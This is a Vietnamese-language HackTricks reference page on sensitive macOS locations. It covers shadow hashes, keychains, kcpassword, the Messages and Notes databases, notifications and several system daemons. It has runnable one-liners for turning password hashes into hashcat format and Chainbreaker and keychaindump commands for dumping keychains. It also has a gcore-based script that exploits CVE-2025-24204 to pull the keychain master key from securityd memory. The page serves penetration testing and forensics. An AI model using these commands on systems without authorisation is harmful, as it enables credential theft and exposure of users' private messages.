# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Các vị trí nhạy cảm và daemon đáng chú ý trên macOS

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Mật khẩu

### <span class="translation-source-anchor" id="shadow-passwords"></span>Mật khẩu bóng

Mật khẩu bóng được lưu cùng cấu hình của người dùng trong các tệp plist tại **`/var/db/dslocal/nodes/Default/users/`**.\
Có thể dùng lệnh một dòng sau để trích xuất **toàn bộ thông tin về người dùng** (bao gồm thông tin hàm băm):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Các tập lệnh như tập lệnh này**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) hoặc [**tập lệnh này**](https://github.com/octomagon/davegrohl.git) có thể được dùng để chuyển hàm băm sang **định dạng** **hashcat**.

Một lệnh một dòng khác sẽ trích xuất thông tin đăng nhập của tất cả tài khoản không phải dịch vụ ở định dạng hashcat `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Một cách khác để lấy `ShadowHashData` của người dùng là dùng `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Chuyển đổi ShadowHashData đã sao chép trên Linux

Nếu thuộc tính được sao chép sang máy Linux dùng để bẻ khóa, hãy chỉ lưu **các byte dạng thập lục phân** của nó (không lưu nhãn `ShadowHashData:`) vào `shadowhash.hex`. Trên Ubuntu, `libplist-utils` chuyển đổi plist nhị phân đã giải mã thành XML dễ đọc mà không cần `plutil` của macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Trong XML, hãy dùng `iterations` cùng `salt` và `entropy` dạng base64 từ **`SALTED-SHA512-PBKDF2`**, không dùng bộ xác minh SRP riêng. Đặt `salt_b64` và `entropy_b64` lần lượt thành nội dung XML tương ứng.`<data>` Giải mã chúng thành hex rồi ghép thành một dòng theo dạng `$ml$<iterations>$<salt_hex>$<entropy_hex>` cho chế độ Hashcat `7100`. Đây là quá trình đoán mật khẩu ngoại tuyến sau khi thu thập hàm băm bằng quyền đặc biệt, không phải phương thức xâm nhập ban đầu hay leo thang đặc quyền.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Tệp này **chỉ được dùng** khi hệ thống khởi động ở **chế độ một người dùng** (vì vậy không thường xuyên lắm).

### <span class="translation-source-anchor" id="keychain-dump"></span>Trích xuất Keychain

Lưu ý rằng khi dùng tệp nhị phân security để **trích xuất mật khẩu đã giải mã**, người dùng sẽ được nhắc cho phép thao tác này vài lần.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Trên các phiên bản macOS hiện đại, các kho dữ liệu nền đáng chú ý nhất thường là **`~/Library/Keychains/login.keychain-db`** và **`/Library/Keychains/System.keychain`**. Chúng là các tệp dựa trên SQLite, nhưng quyền truy cập văn bản thuần vẫn do **`securityd`** quản lý: đánh cắp cơ sở dữ liệu thô chủ yếu chỉ giúp lấy siêu dữ liệu và các khối dữ liệu đã mã hóa, trừ khi bạn cũng khôi phục được mật khẩu người dùng, `SystemKey` hoặc khóa chính trong bộ nhớ.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Dựa trên bình luận này [juuso/keychaindump#10 (comment)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), có vẻ các công cụ này không còn hoạt động trên Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Tổng quan về Keychaindump

Một công cụ có tên **keychaindump** đã được phát triển để trích xuất mật khẩu từ keychain của macOS, nhưng công cụ này gặp hạn chế trên các phiên bản macOS mới hơn như Big Sur, như đã nêu trong một [cuộc thảo luận](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Việc sử dụng **keychaindump** đòi hỏi kẻ tấn công phải giành quyền truy cập và leo thang đặc quyền lên **root**. Công cụ này khai thác thực tế rằng theo mặc định, chuỗi khóa được mở khóa khi người dùng đăng nhập để thuận tiện, cho phép các ứng dụng truy cập mà không cần liên tục yêu cầu mật khẩu của người dùng. Tuy nhiên, nếu người dùng chọn khóa chuỗi khóa sau mỗi lần sử dụng, **keychaindump** sẽ không còn hiệu quả.

**Keychaindump** hoạt động bằng cách nhắm mục tiêu vào một tiến trình cụ thể có tên **securityd**, được Apple mô tả là một daemon xử lý các hoạt động ủy quyền và mật mã, đóng vai trò thiết yếu trong việc truy cập chuỗi khóa. Quá trình trích xuất bao gồm việc xác định **Khóa chính** được tạo ra từ mật khẩu đăng nhập của người dùng. Khóa này rất cần thiết để đọc tệp chuỗi khóa. Để tìm **Khóa chính**, **keychaindump** quét vùng heap bộ nhớ của **securityd** bằng lệnh `vmmap`, tìm các khóa tiềm năng trong những vùng được đánh dấu là `MALLOC_TINY`. Lệnh sau được dùng để kiểm tra các vị trí bộ nhớ này:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Sau khi xác định các khóa chính tiềm năng, **keychaindump** tìm kiếm trong các vùng heap một mẫu cụ thể (`0x0000000000000018`) cho biết đây có thể là khóa chính. Để sử dụng khóa này, cần thực hiện thêm các bước, bao gồm giải làm rối, như được trình bày trong mã nguồn của **keychaindump**. Các nhà phân tích tập trung vào lĩnh vực này cần lưu ý rằng dữ liệu quan trọng để giải mã chuỗi khóa được lưu trong bộ nhớ của tiến trình **securityd** . Ví dụ về lệnh chạy **keychaindump** :

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>kẻ phá vỡ chuỗi

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) có thể trích xuất các loại thông tin sau từ chuỗi khóa macOS theo cách bảo toàn tính toàn vẹn pháp chứng:

- Mật khẩu chuỗi khóa dạng băm, phù hợp để bẻ khóa bằng [hashcat](https://hashcat.net/hashcat/) hoặc [John the Ripper](https://www.openwall.com/john/)
- Mật khẩu Internet
- Mật khẩu thông thường
- Khóa riêng
- Khóa công khai
- Chứng chỉ X509
- Ghi chú bảo mật
- Mật khẩu Appleshare

Nếu có mật khẩu mở khóa chuỗi khóa, khóa chính lấy được bằng [volafox](https://github.com/n0fate/volafox) hoặc [volatility](https://github.com/volatilityfoundation/volatility), hoặc tệp mở khóa như SystemKey, Chainbreaker cũng sẽ cung cấp mật khẩu dạng văn bản thuần.

Nếu không có một trong các phương thức mở khóa Chuỗi khóa này, Chainbreaker sẽ hiển thị mọi thông tin khả dụng khác.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Trích xuất các khóa chuỗi khóa**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Trích xuất các khóa chuỗi khóa (kèm mật khẩu) bằng SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Trích xuất các khóa chuỗi khóa (kèm mật khẩu) bằng cách bẻ khóa giá trị băm**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Trích xuất khóa chuỗi khóa (kèm mật khẩu) bằng bản kết xuất bộ nhớ**

[Làm theo các bước này](../index.html#dumping-memory-with-osxpmem) để thực hiện **bản kết xuất bộ nhớ**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Trích xuất khóa chuỗi khóa (kèm mật khẩu) bằng mật khẩu người dùng**

Nếu biết mật khẩu người dùng, bạn có thể dùng mật khẩu đó để **trích xuất và giải mã các chuỗi khóa thuộc về người dùng**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Khóa chính của chuỗi khóa thông qua quyền `gcore` (CVE-2025-24204)

macOS 15.0 (Sequoia) được phát hành kèm `/usr/bin/gcore` có quyền **`com.apple.system-task-ports.read`** , nên bất kỳ quản trị viên cục bộ nào (hoặc ứng dụng có chữ ký độc hại) cũng có thể kết xuất **bộ nhớ của bất kỳ tiến trình nào, ngay cả khi SIP/TCC được thực thi**. Kết xuất `securityd` làm lộ **khóa chính của chuỗi khóa** ở dạng rõ và cho phép bạn giải mã `login.keychain-db` mà không cần mật khẩu người dùng.<sup>[[1]](#references)</sup>

**Cách tái hiện nhanh trên các bản dựng dễ bị tấn công (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Đưa khóa hex đã trích xuất vào Chainbreaker (`--key <hex>`) để giải mã chuỗi khóa đăng nhập. Apple đã loại bỏ quyền này trong **macOS 15.3+**, vì vậy cách này chỉ hoạt động trên các bản dựng Sequoia chưa được vá hoặc các hệ thống vẫn giữ tệp nhị phân dễ bị tấn công.

### kcpassword

Tệp **kcpassword** lưu **mật khẩu đăng nhập của người dùng**, nhưng chỉ khi chủ sở hữu hệ thống đã **bật đăng nhập tự động**. Do đó, người dùng sẽ được đăng nhập tự động mà không cần nhập mật khẩu (điều này không an toàn lắm).

Mật khẩu được lưu trong tệp **`/etc/kcpassword`** dưới dạng XOR với khóa **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Nếu mật khẩu người dùng dài hơn khóa, khóa sẽ được dùng lại.\
Nhờ vậy, khá dễ khôi phục mật khẩu, chẳng hạn bằng các tập lệnh như [**tập lệnh này**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Thông tin đáng chú ý trong cơ sở dữ liệu

### <span class="translation-source-anchor" id="messages"></span>Tin nhắn

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Thông báo

Trước **Sequoia**, bạn thường có thể tìm thấy kho dữ liệu của Trung tâm thông báo tại **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. Trong **Sequoia+** , Apple đã chuyển kho dữ liệu này vào vùng chứa nhóm được TCC bảo vệ **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

Phần lớn thông tin đáng chú ý được lưu trong các cột **blob** , vì vậy bạn cần trích xuất nội dung đó và chuyển đổi thành định dạng con người có thể đọc được (`plutil -p -`, `strings` hoặc một trình phân tích cú pháp nhỏ). Ví dụ sàng lọc nhanh:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Các sự cố quyền riêng tư gần đây (cơ sở dữ liệu NotificationCenter)

- Trong macOS **14.7–15.1** , Apple lưu nội dung biểu ngữ trong cơ sở dữ liệu SQLite `db2/db` mà không che dữ liệu đúng cách. Các CVE **CVE-2024-44292/44293/40838/54504** cho phép bất kỳ người dùng cục bộ nào đọc nội dung thông báo của người dùng khác chỉ bằng cách mở cơ sở dữ liệu (không có lời nhắc TCC).<sup>[[3]](#references)</sup>
- Apple đã giảm thiểu vấn đề này bằng cách chuyển cơ sở dữ liệu vào `group.com.apple.usernoted` và bảo vệ bằng TCC trên các bản dựng Sequoia mới hơn, vì vậy trên các hệ thống hiện tại, thông thường bạn cần đúng ngữ cảnh người dùng hoặc cách vượt qua TCC để đọc dữ liệu.<sup>[[4]](#references)</sup>
- Trên các thiết bị đầu cuối cũ, hãy sao chép các tệp `db`, `db-wal` và `db-shm` cùng lúc trước khi cập nhật hoặc khởi động lại nếu bạn muốn giữ lại các hiện vật.

### <span class="translation-source-anchor" id="notes"></span>Ghi chú

Có thể tìm thấy **ghi chú** của người dùng tại `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Nếu dòng lệnh ngắn ở trên tạo ra quá nhiều kết quả nhiễu, hãy xuất `ZICNOTEDATA.ZDATA`, giải nén bằng gunzip rồi phân tích protobuf: cách này thường đáng tin cậy hơn chạy trực tiếp `strings` trên SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Tác vụ nền / Mục đăng nhập

Kể từ **Ventura**, các mục đăng nhập được người dùng chấp thuận và một số tác vụ nền được theo dõi trong các kho **BTM** như **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** và bộ nhớ đệm hệ thống có phiên bản **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Các tệp này hữu ích để nhanh chóng xác định cơ chế duy trì, công cụ trợ giúp và một số mục nền do MDM quản lý:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Để tìm hiểu về cơ chế duy trì và nội bộ BTM, hãy xem [trang các vị trí tự khởi động](../../macos-auto-start-locations.md#login-items) và [ghi chú về Quản lý tác vụ nền](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Tùy chọn

Trong các ứng dụng macOS, tùy chọn nằm trong **`$HOME/Library/Preferences`** , còn trong iOS thì nằm ở `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

Trong macOS, có thể dùng công cụ dòng lệnh **`defaults`** để **sửa đổi tệp Tùy chọn**.

**`/usr/sbin/cfprefsd`** sở hữu các dịch vụ XPC `com.apple.cfprefsd.daemon` và `com.apple.cfprefsd.agent`, đồng thời có thể được gọi để thực hiện các thao tác như sửa đổi tùy chọn.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>Tệp danh sách quyền của OpenDirectory

Tệp `/System/Library/OpenDirectory/permissions.plist` chứa các quyền áp dụng cho thuộc tính nút và được SIP bảo vệ.\
Tệp này cấp quyền cho những người dùng cụ thể theo UUID (chứ không phải uid), để họ có thể truy cập một số thông tin nhạy cảm như `ShadowHashData`, `HeimdalSRPKey` và `KerberosKeys`, cùng những thông tin khác:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Thông báo hệ thống

### <span class="translation-source-anchor" id="darwin-notifications"></span>Thông báo Darwin

Daemon chính xử lý thông báo là **`/usr/sbin/notifyd`**. Để nhận thông báo, ứng dụng khách phải đăng ký thông qua cổng Mach `com.apple.system.notification_center` (kiểm tra bằng `sudo lsmp -p <pid notifyd>`). Có thể cấu hình daemon bằng tệp `/etc/notify.conf`.

Tên dùng cho thông báo là các tên theo quy ước DNS đảo ngược và không trùng nhau. Khi một thông báo được gửi đến một tên, ứng dụng khách đã cho biết có thể xử lý thông báo đó sẽ nhận được nó.

Có thể kết xuất trạng thái hiện tại (và xem tất cả tên) bằng cách gửi tín hiệu SIGUSR2 đến tiến trình notifyd rồi đọc tệp được tạo: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Trung tâm thông báo phân tán

**Trung tâm thông báo phân tán** , có tệp nhị phân chính là **`/usr/sbin/distnoted`**, là một cách khác để gửi thông báo. Nó cung cấp một số dịch vụ XPC và thực hiện một số kiểm tra nhằm xác minh ứng dụng khách.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Thông báo đẩy của Apple (APN)

Trong trường hợp này, các ứng dụng có thể đăng ký **chủ đề**. Ứng dụng khách sẽ tạo mã thông báo bằng cách liên hệ với máy chủ của Apple thông qua **`apsd`**.\
Sau đó, các nhà cung cấp cũng sẽ tạo một mã thông báo và có thể kết nối với máy chủ của Apple để gửi thông báo đến các ứng dụng khách. Các thông báo này sẽ được **`apsd`** nhận cục bộ, rồi chuyển tiếp đến ứng dụng đang chờ thông báo.

Các tùy chọn nằm trong `/Library/Preferences/com.apple.apsd.plist`.

Có một cơ sở dữ liệu cục bộ chứa các thông báo, nằm trong macOS tại `/Library/Application\ Support/ApplePushService/aps.db` và trong iOS tại `/var/mobile/Library/ApplePushService`. Cơ sở dữ liệu này có 3 bảng: `incoming_messages`, `outgoing_messages` và `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Bạn cũng có thể lấy thông tin về tiến trình nền và các kết nối bằng cách dùng:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Thông báo của người dùng

Đây là những thông báo mà người dùng sẽ thấy trên màn hình:

- **`CFUserNotification`**: Các API này cung cấp cách hiển thị cửa sổ bật lên có thông báo trên màn hình.
- **Bảng tin**: Trên iOS, tính năng này hiển thị một biểu ngữ sẽ biến mất và được lưu trong Trung tâm thông báo.
- **`NSUserNotificationCenter`**: Dịch vụ trung tâm thông báo cũ trên macOS. Trong các phiên bản cũ hơn, cơ sở dữ liệu thường nằm ở `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; kể từ Sequoia trở đi, cơ sở dữ liệu được chuyển đến `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [HelpNetSecurity – Quyền gcore trên macOS cho phép trích xuất khóa chính của Keychain (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Bảo mật nền tảng Apple – Bảo vệ dữ liệu Keychain](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Rò rỉ dữ liệu SQLite của Trung tâm thông báo (CVE-2024-44292 và các lỗi khác)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple giải quyết những lo ngại về quyền riêng tư xung quanh cơ sở dữ liệu Trung tâm thông báo trong macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Bẻ khóa mật khẩu macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Ví dụ về hàm băm của Hashcat – macOS v10.8 trở lên (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
